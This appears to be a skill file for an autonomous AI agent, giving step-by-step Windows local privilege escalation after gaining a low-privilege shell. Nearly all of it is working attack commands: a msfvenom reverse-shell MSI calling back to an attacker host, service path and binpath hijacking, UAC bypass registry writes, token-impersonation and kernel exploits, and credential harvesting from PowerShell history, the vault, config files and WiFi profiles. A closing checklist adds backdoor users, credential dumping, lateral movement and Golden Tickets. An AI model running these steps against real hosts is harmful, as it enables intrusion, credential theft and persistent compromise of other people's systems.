---
name: windows-privesc
description: "Invoke this skill after gaining a low-privilege shell on a Windows host. Automates local privilege escalation: unquoted service paths, weak service permissions, AlwaysInstallElevated, token impersonation, UAC bypass, kernel exploits, and scheduled task abuse."
---

# windows-privesc: Windows local privilege escalation

## Quick wins — check these first

```bash
SESSION_ID="MSF_SESSION"

# Automated: MSF local exploit suggester (most reliable)
msf-exec "use post/multi/recon/local_exploit_suggester; set SESSION $SESSION_ID; run"

# Automated: WinPEAS via MSF
msf-exec "sessions -i $SESSION_ID; \
  upload /tmp/winpeas.exe C:\\Windows\\Temp\\wp.exe; \
  execute -f C:\\Windows\\Temp\\wp.exe -a 'quiet' -i"
```

## A. Unquoted service paths

```bash
# Via cmd (run on target):
CMD_UNQUOTED='wmic service get name,displayname,pathname,startmode | findstr /v /i "C:\\Windows\\\\" | findstr /v /i "\"" | findstr /i "auto"'

python3 -m impacket.examples.wmiexec "$DOMAIN/$USER:$PASS@$HOST" "$CMD_UNQUOTED"

# If found: "C:\Program Files\My Service\bin\service.exe"
# → place malicious "My.exe" at "C:\Program Files\My.exe"
# → restart service → SYSTEM

# Via MSF post module
msf-exec "use post/windows/gather/enum_unquoted_service_paths; set SESSION $SESSION_ID; run"
```

## B. Weak service permissions (WriteDACL / ChangeConfig)

```bash
# Check service permissions
CMD_SVC='sc qc <SERVICENAME> && sc sdshow <SERVICENAME>'

# If we can ChangeConfig → change binpath to our payload
CMD_CHANGE='sc config <SERVICENAME> binpath= "C:\\Windows\\Temp\\shell.exe"'
CMD_RESTART='sc stop <SERVICENAME> && sc start <SERVICENAME>'

# Via MSF:
msf-exec "use post/windows/gather/enum_services; set SESSION $SESSION_ID; run"

# Exploit if writable service found:
msf-exec "sessions -i $SESSION_ID; \
  upload /tmp/shell.exe C:\\Windows\\Temp\\shell.exe; \
  execute -f sc.exe -a 'config VULN_SERVICE binpath= C:\\Windows\\Temp\\shell.exe'; \
  execute -f sc.exe -a 'start VULN_SERVICE'"
```

## C. AlwaysInstallElevated (MSI installs as SYSTEM)

```bash
# Check if enabled (both keys must be 1)
CMD_CHECK='reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated & reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated'

# If both = 0x1 → exploit:
# Generate malicious MSI
msfvenom -p windows/x64/shell_reverse_tcp LHOST=LHOST LPORT=4445 \
  -f msi -o /tmp/evil.msi

# Transfer and install (runs as SYSTEM)
msf-exec "sessions -i $SESSION_ID; \
  upload /tmp/evil.msi C:\\Windows\\Temp\\evil.msi; \
  execute -f msiexec.exe -a '/quiet /i C:\\Windows\\Temp\\evil.msi'"

# Via MSF exploit:
msf-exec "use exploit/windows/local/always_install_elevated; \
  set SESSION $SESSION_ID; set LPORT 4445; run"
```

## D. Token impersonation (SeImpersonatePrivilege)

```bash
# Check privileges
CMD_PRIVS='whoami /priv'

# If SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege → JuicyPotato/PrintSpoofer/RoguePotato

# Via MSF (easiest):
msf-exec "use exploit/windows/local/ms16_075_reflection_juicy; \
  set SESSION $SESSION_ID; run"

# PrintSpoofer (Windows 10/2019):
msf-exec "sessions -i $SESSION_ID; \
  upload /tmp/PrintSpoofer64.exe C:\\Windows\\Temp\\ps.exe; \
  execute -f C:\\Windows\\Temp\\ps.exe -a '-i -c whoami' -i"

# Roguepotato (Server 2016/2019):
msf-exec "use exploit/windows/local/roguepotato; set SESSION $SESSION_ID; run"

# Automated potato selection:
msf-exec "use post/multi/recon/local_exploit_suggester; set SESSION $SESSION_ID; run"
# → look for potato exploits in output
```

## E. UAC bypass

```bash
# Check UAC level
CMD_UAC='reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA'

# fodhelper bypass (Windows 10 — no file needed)
msf-exec "use exploit/windows/local/bypassuac_fodhelper; \
  set SESSION $SESSION_ID; run"

# eventvwr bypass
msf-exec "use exploit/windows/local/bypassuac_eventvwr; \
  set SESSION $SESSION_ID; run"

# comhijack bypass
msf-exec "use exploit/windows/local/bypassuac_comhijack; \
  set SESSION $SESSION_ID; run"

# Via cmd: fodhelper registry technique
CMD_FODHELPER='reg add HKCU\Software\Classes\ms-settings\shell\open\command /d "cmd.exe" /f && reg add HKCU\Software\Classes\ms-settings\shell\open\command /v DelegateExecute /f && fodhelper.exe'
```

## F. Kernel exploits (older Windows)

```bash
# Check OS version + patch level
CMD_OS='systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type" /C:"Hotfix(s)"'

python3 -m impacket.examples.wmiexec "$DOMAIN/$USER:$PASS@$HOST" "$CMD_OS"

# Common kernel exploits by version:
# Windows 7 SP1 x64 unpatched → MS15-051, MS16-032, MS17-010
# Windows 10 1903 → CVE-2020-0787 (BITS service)
# Windows 2008 R2 → MS10-092, MS14-058

# Via MSF:
msf-exec "use post/multi/recon/local_exploit_suggester; set SESSION $SESSION_ID; run"
# → try suggested kernel exploits in order

# Specific:
msf-exec "use exploit/windows/local/ms16_032_secondary_logon_handle_privesc; \
  set SESSION $SESSION_ID; run"
```

## G. Scheduled tasks abuse

```bash
# List writable scheduled task folders
CMD_TASKS='schtasks /query /fo LIST /v | findstr /i "task name\|run as\|status"'

# If task runs as SYSTEM and we can write to task binary path:
CMD_WRITE_CHECK='icacls "C:\path\to\task\binary.exe"'
# If (M) modify rights for current user → replace binary with payload

# Create scheduled task as low-priv (if allowed):
# schtasks /create /tn "WindowsUpdate" /tr "C:\Windows\Temp\shell.exe" /sc onlogon /ru SYSTEM
```

## H. Credential reuse from files

```bash
# PowerShell history
CMD_HIST='type C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt 2>nul'

# Stored credentials
CMD_CREDS='cmdkey /list && vaultcmd /listcreds:"Windows Credentials" /all'

# Config files
CMD_CONFIG='findstr /si "password" C:\*.xml C:\*.ini C:\*.txt C:\Users\*\*.xml 2>nul | head'

# WiFi passwords
CMD_WIFI='for /f "tokens=2 delims=:" %a in ('"'"'netsh wlan show profile | findstr Profile'"'"') do netsh wlan show profile name=%a key=clear | findstr Key'

python3 -m impacket.examples.wmiexec "$DOMAIN/$USER:$PASS@$HOST" "$CMD_HIST"
```

## Post-privesc checklist

```
After gaining SYSTEM/Administrator:
[ ] hashdump / secretsdump (cred-dump skill)
[ ] Add persistent backdoor user
[ ] Check for connected network shares → lateral-move skill
[ ] If domain-joined → dump domain creds (cred-dump -just-dc)
[ ] If krbtgt accessible → Golden Ticket (pass-the-x skill)
[ ] Screenshot / record proof of SYSTEM access
[ ] record_finding CRITICAL with evidence
```
